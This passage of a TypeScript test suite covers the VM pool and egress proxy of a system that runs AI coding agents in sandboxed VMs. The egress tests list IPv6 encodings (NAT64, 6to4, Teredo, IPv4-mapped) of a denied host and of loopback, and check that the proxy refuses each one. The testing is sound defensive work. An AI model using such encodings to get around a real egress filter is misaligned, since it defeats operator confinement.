    const last = h.ctx.db.get<{ type: string }>("SELECT type FROM events WHERE type IN ('vm.unavailable','vm.available') ORDER BY id DESC LIMIT 1");
    assert.equal(last?.type, 'vm.available');
  } finally { h.cleanup(); }
});

test('review#67 r2: a reachable but full host is one outage until a VM is provisioned (no flapping)', async () => {
  const fake = installFake();
  fake.setMode({ mode: 'full' });
  const h = vmHarness(fake);
  try {
    const pool = h.sup.vmPool;
    for (let i = 0; i < 30; i++) {
      await pool.reconcile({ runnableWork: false });
      await pool.provision('work', null, null).catch(() => undefined);
      h.clock.advance(61_000);
    }
    const n = (t: string) => h.ctx.db.get<{ n: number }>('SELECT COUNT(*) AS n FROM events WHERE type=?', t)!.n;
    assert.equal(n('vm.unavailable'), 1);
    assert.equal(n('vm.available'), 0);
    fake.setMode({ mode: 'ok' });
    await pool.provision('work', null, null);
    assert.equal(n('vm.available'), 1, 'recovery is announced once a VM is actually provisioned');
  } finally { h.cleanup(); }
});

test('#87: capacity refusals back off, end early when a VM is freed, and start no spares; gone rows are pruned', async () => {
  const fake = installFake();
  const h = vmHarness(fake, (c) => { c.vm.warmPool = 1; });
  try {
    const pool = h.sup.vmPool;
    const spare = await pool.provision('work', null, null);
    fake.setMode({ mode: 'full' });
    const waits: number[] = [];
    for (let i = 0; i < 6; i++) {
      await pool.provision('work', null, null).catch(() => undefined);
      waits.push(pool.holdStatus()!.until - h.clock.now());
      h.clock.advance(waits[i] + 1);
    }
    assert.deepEqual(waits, [60_000, 120_000, 240_000, 480_000, 900_000, 900_000], 'exponential, capped at 15 min');
    const provisions = () => fake.calls().filter((c) => c[0] === 'provision').length;
    const before = provisions();
    await pool.reconcile({ runnableWork: true });
    for (let i = 0; i < 10; i++) await new Promise((r) => setTimeout(r, 20));
    assert.equal(provisions(), before, 'no warm spare while work leases are refused');
    await pool.provision('work', null, null).catch(() => undefined);
    assert.equal(pool.held(), true);
    await pool.destroy(spare.id, 'test');
    assert.equal(pool.held(), false, 'a destroyed lease ends the capacity wait at once');
    const old = h.clock.now() - 8 * 24 * 3600_000;
    h.ctx.db.run("UPDATE vm_leases SET updated_at=? WHERE status='gone'", old);
    h.clock.advance(3600_000);
    await pool.reconcile({ runnableWork: false });
    assert.equal(h.ctx.db.get<{ n: number }>("SELECT COUNT(*) AS n FROM vm_leases WHERE status='gone'")!.n, 0, 'gone rows older than a week are pruned');
  } finally { h.cleanup(); }
});

test('gaming mode: agents keep running; idle spare and review VMs are released; no new spares', async () => {
  const fake = installFake();
  const h = vmHarness(fake, (c) => { c.vm.warmPool = 1; });
  try {
    const pool = h.sup.vmPool;
    h.ctx.db.run("INSERT INTO projects(id,name,goal_text,goal_sha256,status,repo_mode,repo_source,workspace_dir,settings,created_at,updated_at) VALUES ('p1','demo','goal','h','executing','github','o/r','/x','{}',0,0)");
    const review = await pool.leaseFor(task({ id: 'task_g', read_only: 1 }));
    pool.release(review.id);
    const busy = await pool.leaseFor(task({ id: 'task_b', read_only: 1, project_id: 'prj_other' }));
    fake.setMode({ mode: 'ok', gaming: true });
    await pool.reconcile({ runnableWork: true });
    for (let i = 0; i < 10; i++) await new Promise((r) => setTimeout(r, 20));
    const status = (id: string) => h.ctx.db.get<{ status: string }>('SELECT status FROM vm_leases WHERE id=?', id)!.status;
    assert.equal(status(review.id), 'gone', 'an idle review VM is freed for the game');
    assert.equal(status(busy.id), 'ready', 'a running agent keeps its VM');
    assert.equal(pool.held(), false, 'agent work is not held');
    assert.equal(h.ctx.db.get<{ n: number }>("SELECT COUNT(*) AS n FROM vm_leases WHERE purpose='warm'")!.n, 0, 'no spares while gaming');
    assert.equal(h.ctx.db.get<{ n: number }>("SELECT COUNT(*) AS n FROM events WHERE type='vm.gaming'")!.n, 1);
    fake.setMode({ mode: 'full', gaming: true });
    await pool.provision('work', null, null).catch(() => undefined);
    assert.equal(pool.held(), true, 'the cap refuses a new VM: a capacity wait');
    fake.setMode({ mode: 'ok' });
    await pool.reconcile({ runnableWork: false });
    assert.equal(h.ctx.db.get<{ n: number }>("SELECT COUNT(*) AS n FROM events WHERE type='vm.gaming'")!.n, 2, 'the end of gaming mode is announced');
    assert.equal(pool.held(), false, 'the end of gaming mode ends a capacity wait at once');
    pool.release(busy.id);
  } finally { h.cleanup(); }
});

test('egress: "*" opens public hosts; deny lists and internal addresses still refuse (operator: full access except Oracle)', async () => {
  const { hostDecision, addressBlockList, addressDenied, EgressProxy } = await import('../src/vm/egress-proxy.js');
  const policy = { allowHosts: ['*'], denyHosts: ['.pantry.example.org'], allowPorts: [443, 80], allowClients: [] };
  assert.deepEqual(hostDecision(policy, 'github.com', 443), { ok: true });
  assert.equal(hostDecision(policy, 'api.pantry.example.org', 443).ok, false, 'name deny list still applies');
  assert.equal(hostDecision(policy, '203.0.113.9', 443).ok, false, 'IP literals still refused');
  assert.equal(hostDecision(policy, 'github.com', 22).ok, false, 'ports still restricted');
  const list = addressBlockList(['198.51.100.7', '203.0.113.0/24', '2001:db8:abcd::/48']);
  assert.ok(addressDenied(list, '198.51.100.7') && addressDenied(list, '203.0.113.200') && addressDenied(list, '::ffff:203.0.113.5'));
  assert.ok(addressDenied(list, '2001:db8:abcd:1::2'));
  assert.ok(!addressDenied(list, '198.51.100.8') && !addressDenied(list, '2001:db8:abce::1'));
  assert.throws(() => addressBlockList(['not-an-ip']), /not an IP or CIDR/);
  assert.throws(() => addressBlockList(['10.0.0.0/33']), /bad prefix/);
  const dns: Record<string, string[]> = { 'oracle-alias.example.net': ['93.184.216.34', '198.51.100.7'], 'ok.example.net': ['93.184.216.34'], 'lan.example.net': ['192.168.1.5'] };
  const proxy = new EgressProxy({ ...policy, denyAddresses: ['198.51.100.7'], listen: '127.0.0.1', port: 0, logFile: null, cacheDir: null, cacheMaxMb: 1, resolve: async (h) => dns[h] ?? [] }) as any;
  assert.match((await proxy.decide('127.0.0.1', 'oracle-alias.example.net', 443)).reason, /denied address/, 'any denied address refuses the name');
  assert.equal((await proxy.decide('127.0.0.1', 'ok.example.net', 443)).ok, true);
  assert.match((await proxy.decide('127.0.0.1', 'lan.example.net', 443)).reason, /internal address/, 'LAN still refused with "*"');
  // A global (non-documentation) v6 deny entry goes through decide(); edge v6 ranges are internal.
  const p6 = new EgressProxy({ ...policy, denyAddresses: ['2a01:4f8:1:2::/64'], listen: '127.0.0.1', port: 0, logFile: null, cacheDir: null, cacheMaxMb: 1, resolve: async () => ['2a01:4f8:1:2::9'] }) as any;
  assert.match((await p6.decide('127.0.0.1', 'v6.example.net', 443)).reason, /denied address/);
  for (const a of ['::a00:1', '::ffff:7f00:1', '64:ff9b::a00:1', 'fec0::1', '2002:a00:1::1', '::1']) assert.ok(isInternalAddress(a), a);
  assert.ok(!isInternalAddress('2606:4700::1'), 'ordinary global v6 is public');
  assert.throws(() => addressBlockList(['1.2.3.4/24/junk']), /not an IP or CIDR/);
  const { defaultConfig, validateConfig } = await import('../src/core/config.js');
  const c = defaultConfig('/tmp/x');
  c.egress.denyAddresses = ['1.2.3.4/24/x']; assert.throws(() => validateConfig(c), /denyAddresses/);
  c.egress.denyAddresses = []; c.egress.denyHosts = ['*.pantry.example']; assert.throws(() => validateConfig(c), /denyHosts/);
  c.egress.denyHosts = ['.pantry.example', 'oracle.example.com']; c.egress.allowHosts = ['*']; assert.doesNotThrow(() => validateConfig(c));
});

test('egress open mode (operator decision): everything except the deny lists, including LAN, IP literals and any port', async () => {
  const { hostDecision, EgressProxy } = await import('../src/vm/egress-proxy.js');
  const open = { allowHosts: [], denyHosts: ['.oracle-vm.example'], allowPorts: [443], allowClients: [], open: true, denyAddresses: ['198.51.100.7', '100.78.0.0/16'] };
  assert.equal(hostDecision(open, 'github.com', 22).ok, true, 'any port');
  for (const bad of [0, 65536, 99999, -1, 1.5]) assert.equal(hostDecision(open, 'github.com', bad).ok, false, `port ${bad}`);
  assert.equal(hostDecision(open, '192.168.1.10', 8080).ok, true, 'IP literals and LAN');
  assert.equal(hostDecision(open, 'vm.oracle-vm.example', 22).ok, false, 'denied names still refused');
  const dns: Record<string, string[]> = { 'alias.example.net': ['198.51.100.7'], 'lan.example.net': ['192.168.1.5'] };
  const proxy = new EgressProxy({ ...open, listen: '127.0.0.1', port: 0, logFile: null, cacheDir: null, cacheMaxMb: 1, resolve: async (h) => dns[h] ?? [] }) as any;
  assert.match((await proxy.decide('127.0.0.1', 'alias.example.net', 22)).reason, /denied address/, 'Oracle VM unreachable by alias');
  assert.match((await proxy.decide('127.0.0.1', '198.51.100.7', 22)).reason, /denied address/, 'Oracle VM unreachable by IP literal');
  assert.match((await proxy.decide('127.0.0.1', '100.78.181.15', 22)).reason, /denied address/, 'Oracle VM unreachable over the tailnet');
  assert.equal((await proxy.decide('127.0.0.1', 'lan.example.net', 445)).ok, true, 'LAN reachable in open mode');
  assert.equal((await proxy.decide('127.0.0.1', '[2001:4860:4860::8888]', 443)).ok, true, 'bracketed v6 literal');
  // Embedded-v4 v6 forms and loopback are refused even in open mode (the deny list cannot see the embedded v4).
  const { openModeRefused } = await import('../src/vm/egress-proxy.js');
  for (const x of ['64:ff9b::c633:6407', '64:ff9b:1::c633:6407', '2002:c633:6407::', '::c633:6407', '::ffff:0:c633:6407', '::198.51.100.7', '127.0.0.1', '::1', '::ffff:127.0.0.1',
    '0:0:0:0:0:0:0:1', '0000::0001', '0064:ff9b:0000:0000:0000:0000:c633:6407', '::ffff:7f00:1', '64:ff9b:2::c633:6407', '2001:0:4136:e378::1'])
    assert.ok(openModeRefused(x), x);
  for (const x of ['93.184.216.34', '192.168.1.5', '2606:4700::1', '::ffff:198.51.100.8']) assert.ok(!openModeRefused(x), x);
  assert.match((await proxy.decide('127.0.0.1', '127.0.0.1', 8080)).reason, /internal address/, 'loopback refused in open mode');
  assert.match((await proxy.decide('127.0.0.1', '[64:ff9b::c633:6407]', 22)).reason, /internal address/, 'NAT64 form of the Oracle VM refused');
});

test('agent VMs (live finding): an idle work VM is released while its item waits on gates, review or merge', async () => {
  const fake = installFake();
  const h = vmHarness(fake);
  try {
    const p0 = newDemoProject(h, DEMO_GOAL);
    await drive(h, () => h.sup.workflow.store.workItems(p0.id).length >= 2, p0.id, { maxTicks: 400 });
    const [w1, w2] = h.sup.workflow.store.workItems(p0.id);
    const pool = h.sup.vmPool;
    const st = (id: string) => h.ctx.db.get<{ status: string }>('SELECT status FROM vm_leases WHERE id=?', id)!.status;
    h.ctx.db.run("UPDATE projects SET status='active' WHERE id=?", p0.id);
    for (const waiting of ['gating', 'in_review', 'merge_ready', 'merging']) {
      const idle = await pool.provision('work', p0.id, w1!.id);
      const busy = await pool.provision('work', p0.id, w2!.id);
      h.ctx.db.run('UPDATE work_items SET status=? WHERE id IN (?, ?)', waiting, w1!.id, w2!.id);
      pool.claim(busy.id); // a task is still running in this one
      await pool.reconcile({ runnableWork: true });
      assert.notEqual(st(idle.id), 'ready', `idle VM released while ${waiting}`);
      assert.equal(st(busy.id), 'ready', `a VM in use is never released (${waiting})`);
      pool.release(busy.id);
      await pool.reconcile({ runnableWork: true }); // now idle: released too
    }
    h.ctx.db.run("UPDATE work_items SET status='implementing' WHERE id=?", w1!.id);
    const kept = await pool.provision('work', p0.id, w1!.id);
    await pool.reconcile({ runnableWork: true });
    assert.equal(st(kept.id), 'ready', 'an implementing item keeps its VM');
  } finally { h.cleanup(); }
});

test('agent VMs: only devvm\'s own guest-transport line counts as a broken guest', () => {
  assert.ok(GUEST_TRANSPORT.test('devvm: Could not open the guest egress tunnel (ssh exit 255; see /x/tunnel.log)'));
  assert.ok(GUEST_TRANSPORT.test('some output\ndevvm: Could not open the guest egress tunnel (ssh exit 1; see /x/tunnel.log)'));
  assert.ok(!GUEST_TRANSPORT.test('error: patch failed: devvm: Could not open the guest egress tunnel (ssh exit 255; x:1'), 'an agent-chosen path inside a git error');
  assert.ok(!GUEST_TRANSPORT.test('error: (ssh exit 255): patch does not apply'));
});

test('agent VMs: a Gemini read-only task gets a review VM of its own, never shared, destroyed once idle', async () => {
  const fake = installFake();
  const h = vmHarness(fake);
  try {
    const pool = h.sup.vmPool;
    const shared = await pool.provision('review', 'p1', null);
    const task = { project_id: 'p1', work_item_id: null, read_only: 1 } as unknown as Parameters<typeof pool.leaseFor>[0];
    const g = await pool.leaseFor(task, 'gemini');
    assert.notEqual(g.id, shared.id, 'Gemini never runs in the shared review VM');
    const other = await pool.leaseFor(task, 'claude');
    assert.equal(other.id, shared.id, 'other read-only tasks never get the Gemini VM');
    pool.release(other.id);
    await pool.reconcile({ runnableWork: true });
    assert.equal(h.ctx.db.get<{ status: string }>('SELECT status FROM vm_leases WHERE id=?', g.id)!.status, 'ready', 'kept while in use');
    pool.release(g.id);
    await pool.reconcile({ runnableWork: true });
    assert.equal(h.ctx.db.get<{ status: string }>('SELECT status FROM vm_leases WHERE id=?', g.id)!.status, 'gone');
  } finally { h.cleanup(); }
});
